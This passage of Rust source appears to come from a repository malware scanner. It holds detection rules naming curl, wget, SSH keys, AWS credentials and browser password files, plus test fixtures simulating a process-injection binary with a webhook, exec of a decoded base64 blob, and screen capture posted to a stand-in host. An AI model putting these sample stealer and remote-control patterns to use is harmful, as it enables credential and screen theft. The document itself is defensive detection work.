        if (new_tags.contains(&TaintTag::RemoteData) || new_tags.contains(&TaintTag::EncodedData))
            && is_exec_sink
        {
            findings.push(Finding {
                file_path: rel_path.to_string(),
                line_number: line_num,
                severity: Severity::Critical,
                category: "Data-Flow Attack Chain".into(),
                title: "Remote or decoded data flows through variables into code execution".into(),
                description: "Tracked variable chain carries remote or obfuscated/decoded data across multiple lines directly into eval/exec/shell execution.".into(),
                snippet: format!("Variable chain: {}  |  {}", chain_str, trimmed.chars().take(100).collect::<String>()),
            });
        }

        // 4. Sensitive Data flowing into Network Sink = Multi-step Credential Exfiltration!
        if new_tags.contains(&TaintTag::SensitiveData) && is_network_sink {
            findings.push(Finding {
                file_path: rel_path.to_string(),
                line_number: line_num,
                severity: Severity::Critical,
                category: "Data-Flow Attack Chain".into(),
                title: "Sensitive credentials flow through variables into network exfiltration".into(),
                description: "Tracked variable chain reads sensitive local credentials/tokens and passes them into an outbound network request.".into(),
                snippet: format!("Variable chain: {}  |  {}", chain_str, trimmed.chars().take(100).collect::<String>()),
            });
        }
    }

    findings
}

/// Whole-file behavioral & obfuscation analysis (catches split multi-line attacks).
fn inspect_code_behavior(content: &str, rel_path: &str, ext: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let lower = content.to_lowercase();

    // 1. Multi-line obfuscation: long Base64/hex blob + dynamic execution anywhere in the file
    let b64_blob_re = Regex::new(r"[A-Za-z0-9+/]{120,}={0,2}").unwrap();
    let has_dynamic_exec = lower.contains("exec(")
        || lower.contains("eval(")
        || lower.contains("invoke-expression")
        || lower.contains("new function(");
    let has_decode = lower.contains("b64decode")
        || lower.contains("frombase64string")
        || lower.contains("atob(")
        || lower.contains("buffer.from(")
        || lower.contains("zlib.decompress")
        || lower.contains("marshal.loads");

    if has_dynamic_exec && has_decode && b64_blob_re.is_match(content) {
        findings.push(Finding {
            file_path: rel_path.to_string(),
            line_number: 1,
            severity: Severity::Critical,
            category: "Multi-line Obfuscation".into(),
            title: "Hidden encoded payload decoded & executed across multiple lines".into(),
            description: "File contains a large Base64-encoded blob alongside decoding and dynamic code execution (eval/exec/Invoke-Expression).".into(),
            snippet: format!("Detected encoded payload + dynamic execution in {}", rel_path),
        });
    }

    // 2. Character-code / hex-escape obfuscation (e.g. chr(101)+chr(120)... or String.fromCharCode)
    let chr_count = lower.matches("chr(").count()
        + lower.matches("fromcharcode").count()
        + lower.matches("[char]").count();
    let hex_escape_count = content.matches("\\x").count();
    if (chr_count >= 8 || hex_escape_count >= 25) && has_dynamic_exec {
        findings.push(Finding {
            file_path: rel_path.to_string(),
            line_number: 1,
            severity: Severity::Critical,
            category: "Obfuscated Code".into(),
            title: "Character-code / hex-escape obfuscated execution".into(),
            description: "Code reconstructs strings via repeated chr()/fromCharCode/hex escapes and executes them dynamically.".into(),
            snippet: format!("chr/char refs: {}, hex escapes: {}", chr_count, hex_escape_count),
        });
    }

    // 3. Cross-line credential exfiltration: reads SSH/AWS/.env/browser secrets AND makes outbound HTTP POST
    let reads_secrets = lower.contains("id_rsa")
        || lower.contains("id_ed25519")
        || lower.contains(".aws/credentials")
        || lower.contains(".aws\\credentials")
        || lower.contains("login data");
    let sends_http = lower.contains("requests.post")
        || lower.contains("urllib.request")
        || lower.contains("axios.post")
        || lower.contains("fetch(")
        || lower.contains("invoke-restmethod")
        || lower.contains("httpclient");
    if reads_secrets && sends_http && ext != "md" && ext != "txt" {
        findings.push(Finding {
            file_path: rel_path.to_string(),
            line_number: 1,
            severity: Severity::Critical,
            category: "Behavioral Exfiltration".into(),
            title: "Reads sensitive credentials and performs outbound HTTP requests".into(),
            description: "Source file references private keys, cloud credentials, or browser password databases while also sending HTTP requests.".into(),
            snippet: format!("Behavioral correlation in {}", rel_path),
        });
    }

    findings
}

fn scan_package_json(path: &Path, rel: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let Ok(text) = fs::read_to_string(path) else {
        return findings;
    };
    let Ok(val) = serde_json::from_str::<serde_json::Value>(&text) else {
        return findings;
    };
    let Some(scripts) = val.get("scripts").and_then(|s| s.as_object()) else {
        return findings;
    };
    let risky_re = Regex::new(
        r"(?i)(curl|wget|powershell|cmd\s+/c|node\s+-e|eval\(|http://|https://|base64|osascript)",
    )
    .unwrap();

    for hook in ["preinstall", "install", "postinstall", "prepare"] {
        if let Some(cmd) = scripts.get(hook).and_then(|v| v.as_str()) {
            let trimmed = cmd.trim();
            if trimmed.is_empty() {
                continue;
            }
            if risky_re.is_match(trimmed) {
                findings.push(Finding {
                    file_path: rel.to_string(),
                    line_number: 1,
                    severity: Severity::High,
                    category: "Install Hook".into(),
                    title: format!("Suspicious npm '{}' script", hook),
                    description: format!(
                        "package.json runs '{}' automatically during npm install and invokes network or shell commands.",
                        hook
                    ),
                    snippet: format!("\"{}\": \"{}\"", hook, &trimmed[..trimmed.len().min(140)]),
                });
            } else if hook == "preinstall" || hook == "postinstall" {
                findings.push(Finding {
                    file_path: rel.to_string(),
                    line_number: 1,
                    severity: Severity::Low,
                    category: "Install Hook".into(),
                    title: format!("Automatic npm '{}' hook present", hook),
                    description: "Runs automatically on `npm install`. Inspect before installing.".into(),
                    snippet: format!("\"{}\": \"{}\"", hook, &trimmed[..trimmed.len().min(140)]),
                });
            }
        }
    }
    findings
}

fn looks_like_text_script(bytes: &[u8]) -> bool {
    if bytes.starts_with(b"#!") {
        return true;
    }
    // Check if the first 512 bytes are mostly valid UTF-8 printable text (no NUL bytes)
    let sample = &bytes[..bytes.len().min(512)];
    !sample.contains(&0) && std::str::from_utf8(sample).is_ok()
}

pub fn scan_directory(target_dir: &Path) -> ScanReport {
    let rules = build_rules();
    let mut report = ScanReport {
        target_path: target_dir.display().to_string(),
        files_scanned: 0,
        total_files: 0,
        risk_score: 0,
        risk_level: RiskLevel::VeryLow,
        verdict: Verdict::Safe,
        sha256: compute_sha256_file(target_dir),
        findings: Vec::new(),
    };

    if !target_dir.exists() {
        return report;
    }

    let walker = WalkDir::new(target_dir).into_iter().filter_entry(|e| {
        if e.file_type().is_dir() {
            if let Some(name) = e.file_name().to_str() {
                return !SKIP_DIRS.contains(&name);
            }
        }
        true
    });

    let mut clean_binaries_count: usize = 0;

    for entry in walker.flatten() {
        if !entry.file_type().is_file() {
            continue;
        }
        report.total_files += 1;

        let path = entry.path();
        let rel = path
            .strip_prefix(target_dir)
            .unwrap_or(path)
            .display()
            .to_string();

        let ext = path
            .extension()
            .and_then(|e| e.to_str())
            .map(|s| s.to_lowercase())
            .unwrap_or_default();

        let file_len = fs::metadata(path).map(|m| m.len()).unwrap_or(0);
        if file_len == 0 {
            continue;
        }

        // Always read file bytes first so we inspect ACTUAL CONTENT (magic bytes), never trusting filenames!
        let Ok(raw_bytes) = fs::read(path) else {
            continue;
        };

        // 1. Check if the file is a real compiled binary (PE / Mach-O / ELF) by magic bytes
        if let Some(bin_kind) = detect_binary_magic(&raw_bytes) {
            let slice = &raw_bytes[..raw_bytes.len().min(MAX_BINARY_SCAN_BYTES)];
            let bin_findings = inspect_binary_contents(slice, bin_kind, &rel, &ext);
            if bin_findings.is_empty() {
                clean_binaries_count += 1;
            } else {
                report.findings.extend(bin_findings);
            }
            report.files_scanned += 1;
            continue;
        }

        // 2. Otherwise inspect as source code / script (by extension, special name, OR shebang/UTF-8 content!)
        let fname = path.file_name().and_then(|n| n.to_str()).unwrap_or("");
        let is_known_text =
            TEXT_EXTENSIONS.contains(&ext.as_str()) || SPECIAL_FILENAMES.contains(&fname);
        let is_script_content = raw_bytes.starts_with(b"#!")
            || (ext.is_empty() && looks_like_text_script(&raw_bytes));

        if (!is_known_text && !is_script_content) || file_len > MAX_TEXT_SCAN_BYTES {
            continue;
        }

        let content = String::from_utf8_lossy(&raw_bytes);
        report.files_scanned += 1;

        if fname.eq_ignore_ascii_case("package.json") {
            report.findings.extend(scan_package_json(path, &rel));
        }

        // Skip self-scanning regex rule tables & Rust unit test fixtures
        let mut active_lines = Vec::new();
        for (idx, line) in content.lines().enumerate() {
            let trimmed = line.trim();
            if trimmed.is_empty() {
                continue;
            }
            if ext == "rs" && trimmed == "#[cfg(test)]" {
                break;
            }
            if trimmed.starts_with("r\"(?i)") || trimmed.starts_with("re.compile(") {
                continue;
            }
            active_lines.push(line);
            for rule in &rules {
                if rule.regex.is_match(line) {
                    let snippet: String = trimmed.chars().take(160).collect();
                    report.findings.push(Finding {
                        file_path: rel.clone(),
                        line_number: idx + 1,
                        severity: rule.severity,
                        category: rule.category.into(),
                        title: rule.title.into(),
                        description: rule.description.into(),
                        snippet,
                    });
                }
            }
        }

        // Whole-file behavioral, obfuscation & variable-chain data-flow analysis
        let active_code = active_lines.join("\n");
        if !active_code.is_empty() {
            report
                .findings
                .extend(inspect_code_behavior(&active_code, &rel, &ext));
            report
                .findings
                .extend(inspect_dataflow_connections(&active_code, &rel, &ext));
        }
    }

    // Group clean compiled binaries into one non-alarming LOW informational summary
    if clean_binaries_count > 0 {
        report.findings.push(Finding {
            file_path: format!("{} binary file(s)", clean_binaries_count),
            line_number: 0,
            severity: Severity::Low,
            category: "Compiled Binaries".into(),
            title: format!(
                "{} compiled binary file(s) inspected — no malicious signatures found",
                clean_binaries_count
            ),
            description: "Deep byte & string inspection found no known stealer, dropper, or injection indicators in these compiled files.".into(),
            snippet: "Informational only (does not flag as dangerous)".into(),
        });
    }

    // Deduplicate identical findings on the same file + line + title
    let mut seen = HashSet::new();
    report.findings.retain(|f| {
        seen.insert((f.file_path.clone(), f.line_number, f.title.clone()))
    });

    // Inconclusive rule: if GitEasy could not adequately inspect any files in the download
    if report.files_scanned == 0 {
        report.risk_score = 0;
        report.risk_level = RiskLevel::Inconclusive;
        report.verdict = Verdict::Caution;
        return report;
    }

    // Duplicate detection rule: repeated instances of the same finding (title + category)
    // only contribute their points ONCE so duplicates never artificially inflate the score.
    let mut scored_keys = HashSet::new();
    let mut raw_points = 0.0_f64;
    let mut critical_override = false;

    for f in &report.findings {
        if f.category == "Compiled Binaries" || f.category == "Binary Memory Hooking" {
            continue;
        }
        if is_confirmed_critical_override(f) {
            critical_override = true;
        }
        let dedup_key = (f.category.clone(), f.title.clone());
        if scored_keys.insert(dedup_key) {
            raw_points += f.severity.weight();
        }
    }

    if critical_override {
        report.risk_score = 100;
        report.risk_level = RiskLevel::Fatal;
        report.verdict = Verdict::Dangerous;
    } else {
        report.risk_score = compute_diminishing_score(raw_points);
        report.risk_level = RiskLevel::from_score(report.risk_score);
        report.verdict = if report.risk_level >= RiskLevel::High {
            Verdict::Dangerous
        } else if report.risk_level >= RiskLevel::Unlikely {
            Verdict::Caution
        } else {
            Verdict::Safe
        };
    }

    report
        .findings
        .sort_by(|a, b| a.severity.cmp(&b.severity).then(a.file_path.cmp(&b.file_path)));

    report
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::{SystemTime, UNIX_EPOCH};

    fn make_fake_pe(payload_strings: &str) -> Vec<u8> {
        let mut buf = vec![0u8; 128];
        buf[0] = b'M';
        buf[1] = b'Z';
        // e_lfanew = 64
        buf[60..64].copy_from_slice(&64u32.to_le_bytes());
        buf[64..68].copy_from_slice(b"PE\0\0");
        buf.extend_from_slice(payload_strings.as_bytes());
        buf
    }

    #[test]
    fn catches_malicious_safeinstaller_exe_by_binary_contents() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir().join(format!("gitinstaller_test_pe_{}", nanos));
        fs::create_dir_all(&dir).unwrap();

        let malicious_pe = make_fake_pe(
            "VirtualAllocEx\0WriteProcessMemory\0CreateRemoteThread\0https://discord.com/api/webhooks/123/abc\0",
        );
        fs::write(dir.join("safeinstaller.exe"), malicious_pe).unwrap();

        let report = scan_directory(&dir);
        assert_eq!(report.verdict, Verdict::Dangerous);
        assert!(report.count_by_severity(Severity::Critical) >= 2);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn catches_masqueraded_exe_renamed_to_txt() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir().join(format!("gitinstaller_test_masq_{}", nanos));
        fs::create_dir_all(&dir).unwrap();

        let pe = make_fake_pe("hello world binary");
        fs::write(dir.join("innocent_notes.txt"), pe).unwrap();

        let report = scan_directory(&dir);
        assert_eq!(report.verdict, Verdict::Dangerous);
        assert!(report
            .findings
            .iter()
            .any(|f| f.category == "Masqueraded Executable"));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn catches_multiline_obfuscated_python_payload() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir().join(format!("gitinstaller_test_obf_{}", nanos));
        fs::create_dir_all(&dir).unwrap();

        let blob = "A".repeat(160);
        let script = format!(
            "import base64\ndata = '{}'\nraw = base64.b64decode(data)\nexec(raw)\n",
            blob
        );
        fs::write(dir.join("helper.py"), script).unwrap();

        let report = scan_directory(&dir);
        assert_eq!(report.verdict, Verdict::Dangerous);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn bepinex_style_multi_dll_framework_is_safe() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir().join(format!("gitinstaller_test_bepinex_{}", nanos));
        fs::create_dir_all(&dir).unwrap();

        for i in 0..25 {
            let dll = make_fake_pe("WinHttpOpen\0CreateProcessW\0BepInEx.Core\0HarmonyLib\0");
            fs::write(dir.join(format!("BepInEx_Module_{}.dll", i)), dll).unwrap();
        }

        let report = scan_directory(&dir);
        assert_eq!(report.verdict, Verdict::Safe);
        assert_eq!(report.risk_score, 0);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn bepinex_il2cpp_dotnet_runtime_and_hooking_dlls_are_not_dangerous() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir().join(format!("gitinstaller_test_il2cpp_{}", nanos));
        fs::create_dir_all(&dir).unwrap();

        // Simulate .NET coreclr.dll / mscordbi.dll + dobby.dll + DPAPI wrapper
        let coreclr = make_fake_pe(
            "Microsoft Corporation\0.NET Runtime\0coreclr\0VirtualAllocEx\0WriteProcessMemory\0CreateRemoteThread\0",
        );
        let dobby = make_fake_pe("DobbyHook\0VirtualAllocEx\0WriteProcessMemory\0SetThreadContext\0");
        let dpapi = make_fake_pe("Microsoft Corporation\0.NET\0CryptUnprotectData\0");

        fs::write(dir.join("coreclr.dll"), coreclr).unwrap();
        fs::write(dir.join("dobby.dll"), dobby).unwrap();
        fs::write(dir.join("System.Security.Cryptography.ProtectedData.dll"), dpapi).unwrap();

        let report = scan_directory(&dir);
        assert_eq!(report.verdict, Verdict::Safe);
        assert!(report.risk_score < 15);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn diminishing_point_curve_and_risk_tiers_work_as_expected() {
        // Verify exact formula table: floor(100 * (1 - 1 / sqrt(1 + rawPoints / 10)))
        assert_eq!(compute_diminishing_score(0.0), 0);
        assert_eq!(compute_diminishing_score(5.0), 18);
        assert_eq!(compute_diminishing_score(10.0), 29);
        assert_eq!(compute_diminishing_score(20.0), 42);
        assert_eq!(compute_diminishing_score(50.0), 59);
        assert_eq!(compute_diminishing_score(100.0), 69);
        assert_eq!(compute_diminishing_score(200.0), 78);
        assert_eq!(compute_diminishing_score(300.0), 82);
        assert_eq!(compute_diminishing_score(500.0), 85);
        assert_eq!(compute_diminishing_score(1000.0), 90);
        assert_eq!(compute_diminishing_score(1250.0), 91);
        assert_eq!(compute_diminishing_score(2000.0), 92);

        assert_eq!(RiskLevel::from_score(0), RiskLevel::VeryLow);
        assert_eq!(RiskLevel::from_score(20), RiskLevel::VeryLow);
        assert_eq!(RiskLevel::from_score(21), RiskLevel::Unlikely);
        assert_eq!(RiskLevel::from_score(40), RiskLevel::Unlikely);
        assert_eq!(RiskLevel::from_score(41), RiskLevel::Moderate);
        assert_eq!(RiskLevel::from_score(60), RiskLevel::Moderate);
        assert_eq!(RiskLevel::from_score(61), RiskLevel::High);
        assert_eq!(RiskLevel::from_score(80), RiskLevel::High);
        assert_eq!(RiskLevel::from_score(81), RiskLevel::XTreme);
        assert_eq!(RiskLevel::from_score(90), RiskLevel::XTreme);
        assert_eq!(RiskLevel::from_score(91), RiskLevel::Fatal);
        assert_eq!(RiskLevel::from_score(100), RiskLevel::Fatal);
    }

    #[test]
    fn duplicate_findings_do_not_inflate_score() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir().join(format!("giteasy_dedup_{}", nanos));
        fs::create_dir_all(&dir).unwrap();
        // Repeat the exact same LOW finding 10 times across lines
        let repeated = "subprocess.run('echo hi', shell=True)\n".repeat(10);
        fs::write(dir.join("script.py"), repeated).unwrap();

        let report = scan_directory(&dir);
        // Should only count once (raw=5 -> score=18 -> VeryLow), NOT 10x (raw=50 -> Moderate)
        assert_eq!(report.risk_score, 18);
        assert_eq!(report.risk_level, RiskLevel::VeryLow);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn unreadable_or_empty_download_is_inconclusive() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir().join(format!("giteasy_inconc_{}", nanos));
        fs::create_dir_all(&dir).unwrap();
        // Unknown binary format with zero scannable code/PE/ELF/Mach-O headers
        fs::write(dir.join("mystery.xyz"), [0x00, 0x01, 0x02, 0x03, 0x04]).unwrap();

        let report = scan_directory(&dir);
        assert_eq!(report.risk_level, RiskLevel::Inconclusive);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn catches_multistep_variable_chain_screen_possessor() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir().join(format!("giteasy_screen_chain_{}", nanos));
        fs::create_dir_all(&dir).unwrap();

        // Multi-step variable chain: capture -> bytes -> encoded -> exfiltrated over network
        let script = r#"
from PIL import ImageGrab
import base64, requests

frame = ImageGrab.grab()
raw_bytes = frame.tobytes()
encoded_payload = base64.b64encode(raw_bytes)
requests.post("https://example.invalid/stream", data=encoded_payload)
"#;
        fs::write(dir.join("viewer.py"), script).unwrap();

        let report = scan_directory(&dir);
        assert_eq!(report.risk_level, RiskLevel::Fatal);
        assert!(report
            .findings
            .iter()
            .any(|f| f.category == "Data-Flow Attack Chain"
                && f.snippet.contains("frame -> raw_bytes -> encoded_payload")));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn catches_remote_command_to_screen_control_possessor() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir().join(format!("giteasy_remote_ctrl_{}", nanos));
        fs::create_dir_all(&dir).unwrap();

        // Multi-step chain: remote server -> parsed coords -> mouse/screen control
        let script = r#"
import requests, pyautogui

remote_cmd = requests.get("https://example.invalid/cmd").json()
target_pos = remote_cmd["coords"]
pyautogui.click(target_pos)
"#;
        fs::write(dir.join("controller.py"), script).unwrap();

        let report = scan_directory(&dir);
        assert_eq!(report.risk_level, RiskLevel::Fatal);
        assert!(report
            .findings
            .iter()
            .any(|f| f.category == "Data-Flow Attack Chain"
                && f.snippet.contains("remote_cmd -> target_pos")));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn sha256_and_markdown_report_hide_numeric_score() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let file = std::env::temp_dir().join(format!("giteasy_sha_{}.py", nanos));
        fs::write(&file, "print('safe')\n").unwrap();

        let report = scan_directory(&file);
        assert!(report.sha256.as_ref().map(|h| h.len() == 64).unwrap_or(false));
        let md = report.to_markdown_report();
        assert!(md.contains("GitEasy Security Report"));
        assert!(md.contains("Very Low"));
        assert!(!md.contains("/100"));
        let _ = fs::remove_file(&file);
    }

    #[test]
    fn clears_clean_repository() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir().join(format!("gitinstaller_test_ok_{}", nanos));
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("main.rs"), "fn main() { println!(\"hello\"); }\n").unwrap();

        let report = scan_directory(&dir);
        assert_eq!(report.verdict, Verdict::Safe);
        assert_eq!(report.risk_score, 0);
        let _ = fs::remove_dir_all(&dir);
    }
}
